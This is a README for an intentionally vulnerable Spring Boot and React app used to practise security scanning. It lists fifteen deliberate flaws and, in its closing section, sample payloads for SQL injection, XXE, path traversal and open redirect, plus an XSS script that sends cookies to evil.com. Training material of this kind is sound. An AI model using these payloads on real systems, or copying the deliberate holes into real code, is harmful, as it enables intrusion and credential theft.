# VulnApp — Intentionally Vulnerable Spring Boot + React Application

> ⚠️ **WARNING**: This application contains INTENTIONAL security vulnerabilities for educational purposes.
> **NEVER deploy this to a production environment or expose it to the internet.**

A full-stack vulnerable application designed for security scanning with **OWASP ZAP**, **SonarQube**, and **Snyk**.

---

## 🏗️ Stack

| Layer     | Technology              |
|-----------|-------------------------|
| Backend   | Spring Boot 3.4.x       |
| Language  | Java 21                 |
| Database  | H2 (in-memory)          |
| Frontend  | React 18 + Vite         |
| API       | REST (JSON)             |

---

## 🐛 Intentional Vulnerabilities (OWASP Top 10)

| #  | Vulnerability                         | Location                              | OWASP Category                |
|----|---------------------------------------|---------------------------------------|-------------------------------|
| 1  | SQL Injection                         | `UserController` `/api/users/search`  | A03:2021 Injection            |
| 2  | Cross-Site Scripting (XSS)            | `CommentController`, React frontend   | A03:2021 Injection            |
| 3  | Broken Authentication (hardcoded JWT) | `SecurityConfig`, `JwtUtil`           | A07:2021 Auth Failures        |
| 4  | Sensitive Data Exposure               | `UserController` returns passwords    | A02:2021 Crypto Failures      |
| 5  | Insecure Direct Object Reference      | `/api/users/{id}` no auth check       | A01:2021 Broken Access Control|
| 6  | Security Misconfiguration             | CORS wildcard, H2 console open        | A05:2021 Misconfiguration     |
| 7  | Using Components with Known Vulns     | Old dependency versions in pom.xml    | A06:2021 Vulnerable Components|
| 8  | XML External Entity (XXE)             | `XmlController` `/api/xml/parse`      | A03:2021 Injection            |
| 9  | Insecure Deserialization              | `ObjectController` `/api/object`      | A08:2021 Integrity Failures   |
| 10 | Missing Rate Limiting / CSRF          | All endpoints, no CSRF token          | A01:2021 Broken Access Control|
| 11 | Path Traversal                        | `FileController` `/api/files/read`    | A01:2021 Broken Access Control|
| 12 | Hardcoded Credentials                 | `application.properties`, `JwtUtil`   | A02:2021 Crypto Failures      |
| 13 | Verbose Error Messages                | Global error handler exposes stack    | A05:2021 Misconfiguration     |
| 14 | Open Redirect                         | `RedirectController` `/api/redirect`  | A01:2021 Broken Access Control|
| 15 | Weak Password Storage (MD5)           | `UserService.hashPassword()`          | A02:2021 Crypto Failures      |

---

## 🚀 Running the Application

### Prerequisites
- Java 21+
- Maven 3.9+
- Node.js 20+

### Backend
```bash
cd backend
mvn spring-boot:run
# API available at http://localhost:8080
# H2 Console at http://localhost:8080/h2-console (no password)
```

### Frontend
```bash
cd frontend
npm install
npm run dev
# App available at http://localhost:5173
```

---

## 🔍 Scanning Instructions

### OWASP ZAP
```bash
# Spider + Active Scan via ZAP CLI
docker run -v $(pwd):/zap/wrk/:rw -t ghcr.io/zaproxy/zaproxy:stable \
  zap-full-scan.py \
  -t http://host.docker.internal:8080 \
  -r zap-report.html \
  -J zap-report.json

# Or use ZAP Desktop:
# 1. Open ZAP Desktop
# 2. Automated Scan → URL: http://localhost:8080
# 3. Attack → Run Active Scan
# 4. Check Alerts tab for findings
```

### SonarQube
```bash
# Start SonarQube
docker run -d --name sonarqube -p 9000:9000 sonarqube:community

# Scan backend
cd backend
mvn sonar:sonar \
  -Dsonar.projectKey=vulnapp-backend \
  -Dsonar.host.url=http://localhost:9000 \
  -Dsonar.login=admin \
  -Dsonar.password=admin

# Scan frontend
cd frontend
npx sonar-scanner \
  -Dsonar.projectKey=vulnapp-frontend \
  -Dsonar.sources=src \
  -Dsonar.host.url=http://localhost:9000
```

### Snyk
```bash
# Install Snyk CLI
npm install -g snyk
snyk auth

# Scan backend dependencies
cd backend
snyk test --file=pom.xml

# Scan frontend dependencies
cd frontend
snyk test

# Scan for code issues (SAST)
snyk code test
```

---

## 🧪 Sample Exploit Payloads (for ZAP/manual testing)

### SQL Injection
```
GET /api/users/search?name=' OR '1'='1
GET /api/users/search?name=' UNION SELECT username,password,3,4 FROM users--
```

### XSS
```
POST /api/comments
{"content": "<script>document.location='http://evil.com/steal?c='+document.cookie</script>"}
```

### Path Traversal
```
GET /api/files/read?filename=../../etc/passwd
GET /api/files/read?filename=../application.properties
```

### XXE
```xml
POST /api/xml/parse
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data><value>&xxe;</value></data>
```

### Open Redirect
```
GET /api/redirect?url=http://evil.com
```
